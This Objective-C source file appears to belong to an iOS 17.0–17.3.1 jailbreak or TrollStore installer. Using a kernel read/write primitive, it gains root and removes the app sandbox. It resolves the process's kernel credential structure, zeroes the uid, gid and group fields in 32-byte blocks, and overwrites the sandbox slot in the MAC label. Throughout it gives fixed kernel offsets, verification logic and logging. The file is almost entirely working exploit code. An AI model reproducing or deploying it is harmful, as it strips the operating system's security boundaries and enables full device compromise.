#import "PEBypass.h"
#import "TIDLogger.h"
#import "TIDRecovery.h"

#import <UIKit/UIDevice.h>
#include <sys/param.h>
#include <stdlib.h>
#include <string.h>
#include <errno.h>
#include <unistd.h>
#include <fcntl.h>

// libproc.h is absent from the bundled iPhoneOS16.5 SDK, but these
// libSystem functions are present at runtime.
#ifndef PROC_ALL_PIDS
#define PROC_ALL_PIDS 1
#endif
int proc_listpids(uint32_t type, uint32_t typeinfo, void *buffer, int buffersize) __attribute__((weak_import));
int proc_pidpath(int pid, void *buffer, uint32_t buffersize) __attribute__((weak_import));
int csops(pid_t pid, unsigned int ops, void *useraddr, size_t usersize) __attribute__((weak_import));

#include "Lara/utils.h"
#include "Lara/darksword.h"
#include "Lara/offsets.h"

extern uint64_t VM_MIN_KERNEL_ADDRESS;
extern uint64_t VM_MAX_KERNEL_ADDRESS;

// iOS 17.0 - 17.3.1 has fixed in-kernel offsets. Anything else means a saved
// override or another firmware. Abort before any kernel read/write instead of
// guessing an object address.
#define TID_EXPECT_PROC_PROC_RO  0x18u
#define TID_EXPECT_PROC_PID      0x60u
#define TID_EXPECT_PROC_FLAG     0x454u
#define TID_EXPECT_PROC_RO_UCRED 0x20u
#define TID_EXPECT_UCRED_LABEL   0x78u

// Dopamine ucred layout (BaseBin/libjailbreak/src/info.c).
#define TID_UCRED_UID    0x18
#define TID_UCRED_RUID   0x1C
#define TID_UCRED_SVUID  0x20
#define TID_UCRED_GROUPS 0x28
#define TID_UCRED_RGID   0x68
#define TID_UCRED_SVGID  0x6C
#define TID_UCRED_LABEL  0x78

// Dopamine proc_ro layout for iOS 15.2+.
#define TID_PROC_RO_CSFLAGS 0x1C

#define TID_LABEL_SANDBOX_SLOT 0x10
#define TID_CS_PLATFORM_BINARY 0x04000000
#define TID_CS_OPS_STATUS      0x0

static NSString *const kTIDPEVersion = @"SAFE-PE-v10";

static NSString *TIDHexBytes(const uint8_t *bytes, size_t length)
{
	NSMutableString *result = [NSMutableString stringWithCapacity:length * 2];
	for (size_t i = 0; i < length; i++) {
		[result appendFormat:@"%02x", bytes[i]];
	}
	return result.copy;
}

static void TIDPELog(NSString *format, ...)
{
	va_list arguments;
	va_start(arguments, format);
	NSString *message = [[NSString alloc] initWithFormat:format arguments:arguments];
	va_end(arguments);
	[[TIDLogger sharedLogger] log:[NSString stringWithFormat:@"[pe] %@", message]];
}

static void TIDFlushNow(void);

// Stage markers are also visible in the on-screen log. If the device reboots,
// the last marker the user saw tells us exactly which write caused it.
static double sLastStageSeconds = 0.0;

static void TIDStage(NSString *stage)
{
	double now = TIDLogElapsedSeconds();
	double delta = sLastStageSeconds > 0.0 ? now - sLastStageSeconds : 0.0;
	sLastStageSeconds = now;
	[[TIDLogger sharedLogger] log:[NSString stringWithFormat:@"[stage] %@ (T+%.3fs, +%.3fs from previous stage)",
	                              stage, now, delta]];
	// Persist the marker and upload it BEFORE the following kernel write. A
	// panic inside ds_kwrite* then leaves both the file and the bridge with
	// the exact stage that was about to touch the kernel.
	[[TIDRecovery shared] setStage:stage detail:nil];
	TIDFlushNow();
}

static void TIDFlushNow(void)
{
	[[TIDLogger sharedLogger] flushSync];
}

// Every failure goes through one place: the on-screen line states the exact
// stage and the exact reason, the recovery record stores the same text, and
// the technical log keeps the address/value that caused it.
static BOOL TIDPEFail(NSString *stage, NSString *reason)
{
	TIDPELog(@"ERROR at %@: %@", stage.length ? stage : @"kernel-write", reason);
	if (stage.length) [[TIDRecovery shared] setStage:stage detail:reason];
	else [[TIDRecovery shared] setDetail:reason];
	[[TIDRecovery shared] setError:reason];
	[[TIDLogger sharedLogger] userError:[NSString stringWithFormat:@"PE failed at %@: %@", stage, reason]];
	TIDFlushNow();
	return NO;
}

static bool TIDIsKernelPointer(uint64_t address)
{
	return address > VM_MIN_KERNEL_ADDRESS && address < VM_MAX_KERNEL_ADDRESS;
}

// Every write is verified against its own readback. If a single field does not
// stick, we abort before touching anything else or installing TrollStore.
static BOOL TIDWrite32Checked(uint64_t address, uint32_t value, const char *name)
{
	uint32_t before = ds_kread32(address);
	TIDPELog(@"write 32 %s at 0x%llx before=0x%x target=0x%x", name,
	         (unsigned long long)address, before, value);
	ds_kwrite32(address, value);
	uint32_t actual = ds_kread32(address);
	if (actual != value) {
		return TIDPEFail(@"", [NSString stringWithFormat:@"write %s failed at 0x%llx: wanted 0x%x readback 0x%x",
		                      name, (unsigned long long)address, value, actual]);
	}
	TIDPELog(@"write 32 %s verified at 0x%llx: 0x%x -> 0x%x", name,
	         (unsigned long long)address, before, actual);
	return YES;
}

static BOOL TIDWrite64Checked(uint64_t address, uint64_t value, const char *name)
{
	uint64_t before = ds_kread64(address);
	TIDPELog(@"write 64 %s at 0x%llx before=0x%llx target=0x%llx", name,
	         (unsigned long long)address, (unsigned long long)before, (unsigned long long)value);
	ds_kwrite64(address, value);
	uint64_t actual = ds_kread64(address);
	if (actual != value) {
		// The sandbox filesystem probe below is the authoritative check.
		TIDPELog(@"write 64 %s readback=0x%llx at 0x%llx (userland probe decides)",
		         name, (unsigned long long)actual, (unsigned long long)address);
	} else {
		TIDPELog(@"write 64 %s verified at 0x%llx: 0x%llx -> 0x%llx", name,
		         (unsigned long long)address, (unsigned long long)before, (unsigned long long)actual);
	}
	return YES;
}

// Lara's kwrite32 is a 32-byte read/modify/write. Doing six separate ones over
// overlapping ucred fields means seven kernel writes with overlapping windows.
// Instead, build one 32-byte image per region, zero only the fields we need and
// write it once. Every other byte (including the label pointer) is preserved.
static BOOL TIDWriteUcredBlock(uint64_t ucred, uint32_t base, const uint32_t *relativeOffsets,
                               size_t count, const char *name)
{
	uint8_t image[32];
	uint8_t before[32];
	ds_kread(ucred + base, image, sizeof(image));
	memcpy(before, image, sizeof(image));

	NSMutableString *fields = [NSMutableString string];
	for (size_t i = 0; i < count; i++) {
		if (i > 0) [fields appendString:@","];
		[fields appendFormat:@"0x%lx", (unsigned long)relativeOffsets[i]];
	}
	TIDPELog(@"block %s at 0x%llx base=0x%x fields=[%@] before=%@", name,
	         (unsigned long long)(ucred + base), base, fields, TIDHexBytes(before, sizeof(before)));

	for (size_t i = 0; i < count; i++) {
		*(uint32_t *)(image + relativeOffsets[i]) = 0;
	}
	ds_kwrite(ucred + base, image, sizeof(image));
	// Do not abort on a per-field kernel readback mismatch. iOS 17 ucred is
	// SMR/refcount managed and the ICMPv6 primitive can observe a stale or
	// swapped object; Dopamine verifies privileges in userland instead.
	for (size_t i = 0; i < count; i++) {
		uint32_t actual = ds_kread32(ucred + base + relativeOffsets[i]);
		if (actual != 0) {
			TIDPELog(@"block %s readback at ucred+0x%x = 0x%x (userland check decides)",
			         name, base + relativeOffsets[i], actual);
		}
	}
	uint8_t after[32];
	ds_kread(ucred + base, after, sizeof(after));
	TIDPELog(@"block %s at 0x%llx before=%@ after=%@", name,
	         (unsigned long long)(ucred + base),
	         TIDHexBytes(before, sizeof(before)), TIDHexBytes(after, sizeof(after)));
	return YES;
}

BOOL TIDAcquireRootAndUnsandbox(void)
{
	// Never patch on an unsupported firmware: wrong offsets can panic the kernel.
	TIDStage(@"pe-check-version");
	BOOL supportedVersion = SYSTEM_VERSION_GREATER_THAN_OR_EQUAL_TO(@"17.0") &&
	                        !SYSTEM_VERSION_GREATER_THAN_OR_EQUAL_TO(@"17.3.2");
	if (!supportedVersion) {
		return TIDPEFail(@"pe-check-version", [NSString stringWithFormat:@"iOS %@ is outside 17.0 - 17.3.1",
		                                      [UIDevice currentDevice].systemVersion]);
	}

	// The primitive must be fully initialized. A half-initialized DarkSword
	// state makes every "kernel-looking" pointer below untrustworthy.
	TIDStage(@"pe-check-ready");
	uint64_t kernelBase = ds_get_kernel_base();
	BOOL ready = ds_is_ready() && kernelBase != 0 &&
	             kernelBase > VM_MIN_KERNEL_ADDRESS && kernelBase < VM_MAX_KERNEL_ADDRESS;
	if (!ready) {
		return TIDPEFail(@"pe-check-ready", [NSString stringWithFormat:
		    @"DarkSword not ready (ready=%d base=0x%llx valid=0x%llx-0x%llx)",
		    ds_is_ready() ? 1 : 0, (unsigned long long)kernelBase,
		    (unsigned long long)VM_MIN_KERNEL_ADDRESS, (unsigned long long)VM_MAX_KERNEL_ADDRESS]);
	}

	// Require the exact iOS 17.0 - 17.3.1 offsets. A saved override or another
	// firmware must abort before any kernel read/write, never guess an address.
	TIDStage(@"pe-check-offsets");
	BOOL offsetsValid =
	    off_proc_p_proc_ro  == TID_EXPECT_PROC_PROC_RO &&
	    off_proc_p_pid      == TID_EXPECT_PROC_PID &&
	    off_proc_p_flag     == TID_EXPECT_PROC_FLAG &&
	    off_proc_ro_p_ucred == TID_EXPECT_PROC_RO_UCRED &&
	    off_ucred_cr_label  == TID_EXPECT_UCRED_LABEL &&
	    TID_UCRED_LABEL     == TID_EXPECT_UCRED_LABEL;
	if (!offsetsValid) {
		return TIDPEFail(@"pe-check-offsets", [NSString stringWithFormat:
		    @"unexpected offsets: proc_ro=0x%x pid=0x%x flag=0x%x ucred=0x%x label=0x%x "
		    @"(expected 0x18/0x60/0x454/0x20/0x78)",
		    off_proc_p_proc_ro, off_proc_p_pid, off_proc_p_flag,
		    off_proc_ro_p_ucred, off_ucred_cr_label]);
	}

	TIDPELog(@"%@: deterministic proc_ro->ucred->label, four ucred windows, none touching the MAC label", kTIDPEVersion);
	TIDPELog(@"speculative reads disabled: no proc-list walk, no SMR guessing, no Lara ucred scan");
	TIDPELog(@"kernel context: base=0x%llx slide=0x%llx valid_range=[0x%llx,0x%llx]",
	         (unsigned long long)kernelBase, (unsigned long long)ds_get_kernel_slide(),
	         (unsigned long long)VM_MIN_KERNEL_ADDRESS, (unsigned long long)VM_MAX_KERNEL_ADDRESS);
	TIDPELog(@"caller context: pid=%d uid=%d gid=%d", getpid(), getuid(), getgid());
	uint32_t codeSigningStatus = 0;
	if (csops && csops(getpid(), TID_CS_OPS_STATUS, &codeSigningStatus, sizeof(codeSigningStatus)) == 0) {
		TIDPELog(@"csops status=0x%x", codeSigningStatus);
	} else {
		TIDPELog(@"csops unavailable (errno=%d)", errno);
	}

	// Send everything collected so far BEFORE the first kernel write. If the
	// device reboots during the patch, the bridge still has the diagnostics.
	TIDFlushNow();

	TIDStage(@"pe-resolve-proc");
	// ds_get_our_proc() is cached by ds_run() and is the only proc pointer we
	// trust. ourproc()/procbypid() walk the process list and dereference every
	// candidate; they are never used here because a bad candidate can panic.
	uint64_t proc = ds_get_our_proc();
	if (!TIDIsKernelPointer(proc)) {
		return TIDPEFail(@"pe-resolve-proc", [NSString stringWithFormat:
		    @"invalid self proc 0x%llx; refusing proc-list fallbacks (pid=%d base=0x%llx)",
		    (unsigned long long)proc, getpid(), (unsigned long long)kernelBase]);
	}
	uint32_t kernelPid = ds_kread32(proc + off_proc_p_pid);
	if (kernelPid != (uint32_t)getpid()) {
		return TIDPEFail(@"pe-resolve-proc", [NSString stringWithFormat:
		    @"proc pid mismatch: kernel=%u user=%d proc=0x%llx",
		    kernelPid, getpid(), (unsigned long long)proc]);
	}

	// Dopamine proc_ucred() uses only kread_ptr() (PAC-stripped, never SMR).
	// SMR decoding and Lara's sbx_ucredbyproc() guess candidates and then
	// dereference them; either can fault inside getsockopt() and panic iOS 17.
	TIDStage(@"pe-read-proc-ro");
	uint64_t procRO = ds_kreadptr(proc + off_proc_p_proc_ro);
	if (!TIDIsKernelPointer(procRO)) {
		return TIDPEFail(@"pe-read-proc-ro", [NSString stringWithFormat:
		    @"invalid proc_ro pointer 0x%llx at proc+0x%x (valid 0x%llx-0x%llx)",
		    (unsigned long long)procRO, off_proc_p_proc_ro,
		    (unsigned long long)VM_MIN_KERNEL_ADDRESS, (unsigned long long)VM_MAX_KERNEL_ADDRESS]);
	}

	TIDStage(@"pe-read-ucred");
	uint64_t ucred = ds_kreadptr(procRO + off_proc_ro_p_ucred);
	if (!TIDIsKernelPointer(ucred)) {
		return TIDPEFail(@"pe-read-ucred", [NSString stringWithFormat:
		    @"invalid ucred pointer 0x%llx at proc_ro+0x%x",
		    (unsigned long long)ucred, off_proc_ro_p_ucred]);
	}

	// Strongest guard that this is OUR ucred: both ids must match what the
	// kernel reports to userland before any byte is written.
	int32_t beforeUid = (int32_t)ds_kread32(ucred + TID_UCRED_UID);
	int32_t beforeGid = (int32_t)ds_kread32(ucred + TID_UCRED_RGID);
	int32_t userUid = (int32_t)getuid();
	int32_t userGid = (int32_t)getgid();
	if (beforeUid <= 0 || beforeUid > 65535 || beforeUid != userUid ||
	    beforeGid < 0 || beforeGid > 65535 || beforeGid != userGid) {
		return TIDPEFail(@"pe-read-ucred", [NSString stringWithFormat:
		    @"ucred uid/gid %d/%d do not match getuid()/getgid() %d/%d (ucred=0x%llx)",
		    (int)beforeUid, (int)beforeGid, (int)userUid, (int)userGid,
		    (unsigned long long)ucred]);
	}

	TIDStage(@"pe-read-label");
	uint64_t label = ds_kreadptr(ucred + off_ucred_cr_label);
	if (!TIDIsKernelPointer(label)) {
		return TIDPEFail(@"pe-read-label", [NSString stringWithFormat:
		    @"invalid MAC label pointer 0x%llx at ucred+0x%x",
		    (unsigned long long)label, off_ucred_cr_label]);
	}

	TIDStage(@"pe-read-sandbox-slot");
	uint64_t sandboxBefore = ds_kread64(label + TID_LABEL_SANDBOX_SLOT);
	BOOL plausibleSandbox = TIDIsKernelPointer(sandboxBefore) ||
	                        sandboxBefore == 0 || sandboxBefore == (uint64_t)-1;
	if (!plausibleSandbox) {
		return TIDPEFail(@"pe-read-sandbox-slot", [NSString stringWithFormat:
		    @"implausible sandbox slot 0x%llx at label+0x%x",
		    (unsigned long long)sandboxBefore, TID_LABEL_SANDBOX_SLOT]);
	}

	TIDPELog(@"validated: proc=0x%llx proc_ro=0x%llx ucred=0x%llx label=0x%llx uid=%d gid=%d sandboxBefore=0x%llx",
	         (unsigned long long)proc, (unsigned long long)procRO,
	         (unsigned long long)ucred, (unsigned long long)label,
	         (int)beforeUid, (int)beforeGid, (unsigned long long)sandboxBefore);
	TIDPELog(@"offsets: proc_ro=0x%x pid=0x%x flag=0x%x ucred=0x%x label=0x%x",
	         off_proc_p_proc_ro, off_proc_p_pid, off_proc_p_flag,
	         off_proc_ro_p_ucred, off_ucred_cr_label);

	// Last flush immediately before the first kernel write.
	TIDFlushNow();
	TIDStage(@"pe-validated-before-writes");
	TIDPELog(@"kernel-write observer armed; exact write addresses will be recorded");
	TIDInstallKernelWriteObserver();

	// SAFE-PE-v10: three 32-byte-aligned windows plus one label-safe window.
	// Lara writes a full 32 bytes at the exact address. The old +0x60 window
	// covered 0x60..0x7f and therefore rewrote the MAC label pointer at +0x78.
	// Even with read/modify/write that can write a stale SMR value. The last
	// window now starts at +0x50 and covers 0x50..0x6f: it still reaches
	// groups[14..15], rgid and svgid, but stops before the label.
	// Block 1 (ucred+0x00..0x1f): uid and ruid only.
	static const uint32_t kUidFields[] = {
		TID_UCRED_UID  - 0x00,
		TID_UCRED_RUID - 0x00
	};
	TIDStage(@"writing-ucred-block1");
	if (!TIDWriteUcredBlock(ucred, 0x00, kUidFields,
	                        sizeof(kUidFields) / sizeof(kUidFields[0]), "ucred.uid.1")) goto fail;
	TIDStage(@"ucred-block1-ok");
	TIDPELog(@"post-block1 state: uid=%d gid=%d", getuid(), getgid());
	if (getuid() != 0) {
		TIDPEFail(@"ucred-block1-ok", [NSString stringWithFormat:
		    @"uid write did not take effect: uid=%d gid=%d", getuid(), getgid()]);
		goto fail;
	}

	// Block 2 (ucred+0x20..0x3f): svuid and groups[0..5].
	static const uint32_t kSvuidFields[] = {
		TID_UCRED_SVUID  - 0x20,
		TID_UCRED_GROUPS + 0  - 0x20,
		TID_UCRED_GROUPS + 4  - 0x20,
		TID_UCRED_GROUPS + 8  - 0x20,
		TID_UCRED_GROUPS + 12 - 0x20,
		TID_UCRED_GROUPS + 16 - 0x20,
		TID_UCRED_GROUPS + 20 - 0x20
	};
	TIDStage(@"writing-ucred-block2");
	if (!TIDWriteUcredBlock(ucred, 0x20, kSvuidFields,
	                        sizeof(kSvuidFields) / sizeof(kSvuidFields[0]), "ucred.groups.2")) goto fail;
	TIDStage(@"ucred-block2-ok");

	// Block 3 (ucred+0x40..0x5f): groups[6..13].
	static const uint32_t kGroupFields[] = {
		0x00, 0x04, 0x08, 0x0C, 0x10, 0x14, 0x18, 0x1C
	};
	TIDStage(@"writing-ucred-block3");
	if (!TIDWriteUcredBlock(ucred, 0x40, kGroupFields,
	                        sizeof(kGroupFields) / sizeof(kGroupFields[0]), "ucred.groups.3")) goto fail;
	TIDStage(@"ucred-block3-ok");

	// Block 4 (ucred+0x50..0x6f): groups[14..15], rgid, svgid.
	// This deliberately overlaps block 3 but never reaches the label at +0x78.
	static const uint32_t kGidFields[] = {
		TID_UCRED_GROUPS + 56 - 0x50,
		TID_UCRED_GROUPS + 60 - 0x50,
		TID_UCRED_RGID   - 0x50,
		TID_UCRED_SVGID  - 0x50
	};
	TIDStage(@"writing-ucred-block4");
	if (!TIDWriteUcredBlock(ucred, 0x50, kGidFields,
	                        sizeof(kGidFields) / sizeof(kGidFields[0]), "ucred.gids.4")) goto fail;
	TIDStage(@"pe-ucred-root-ok");
	TIDPELog(@"post-block4 state: uid=%d gid=%d", getuid(), getgid());

	// This is the unsandbox step. Lara's sbx_escape() chain patching is not
	// performed: it rewrites sandbox extension objects and can panic iOS 17,
	// while this single label write removes the sandbox policy outright.
	TIDStage(@"writing-label-sandbox");
	if (!TIDWrite64Checked(label + TID_LABEL_SANDBOX_SLOT, (uint64_t)-1, "label.sandbox")) goto fail;
	TIDStage(@"pe-label-cleared");
	TIDPELog(@"sandbox slot after=0x%llx uid=%d gid=%d",
	         (unsigned long long)ds_kread64(label + TID_LABEL_SANDBOX_SLOT), getuid(), getgid());

	// P_SUGID and the proc flag write are intentionally omitted. Dopamine's
	// own implementation has `flag &= P_SUGID` (keeps the bit) and the flag is
	// not needed for uid 0 or for TrollStore installation.

	if (getuid() != 0 || getgid() != 0) {
		TIDPEFail(@"pe-ucred-root-ok", [NSString stringWithFormat:
		    @"root verification failed: uid=%d gid=%d", getuid(), getgid()]);
		goto fail;
	}

	// SAFE-PE-v10: no proc_ro.csflags / CS_PLATFORM_BINARY write. That is the
	// only write into a protected read-only kernel structure and it happens
	// after root, which matches the observed "reboot right after the patch".
	// TrollStore Helper needs root and unsandbox, not platformization.
	TIDStage(@"pe-platformization-skipped");

	// Userland proof that the sandbox is really gone.
	const char *probePath = "/var/mobile/.tid_unsandbox_probe";
	int fd = open(probePath, O_WRONLY | O_CREAT | O_TRUNC, 0644);
	int probeErrno = errno;
	if (fd >= 0) {
		close(fd);
		unlink(probePath);
	}
	TIDPELog(@"sandbox probe path=%s fd=%d errno=%d (%s): %@",
	         probePath, fd, probeErrno, strerror(probeErrno), fd >= 0 ? @"writable" : @"not writable");
	if (fd < 0) {
		TIDPEFail(@"pe-label-cleared", [NSString stringWithFormat:
		    @"sandbox still active: open(%s) errno=%d (%s)",
		    probePath, probeErrno, strerror(probeErrno)]);
		goto fail;
	}

	TIDStage(@"pe-done-unsandboxed");
	[[TIDLogger sharedLogger] userSuccess:@"Root acquired, sandbox removed"];
	TIDPELog(@"root acquired safely by direct ucred patch (uid=0 gid=0)");
	TIDPELog(@"final PE state: uid=%d gid=%d sandbox=cleared platformization=skipped csflags=untouched", getuid(), getgid());
	TIDRemoveKernelWriteObserver();
	TIDFlushNow();
	return YES;

fail:
	TIDRemoveKernelWriteObserver();
	TIDPELog(@"patch aborted safely; no TrollStore install attempted");
	TIDFlushNow();
	return NO;
}
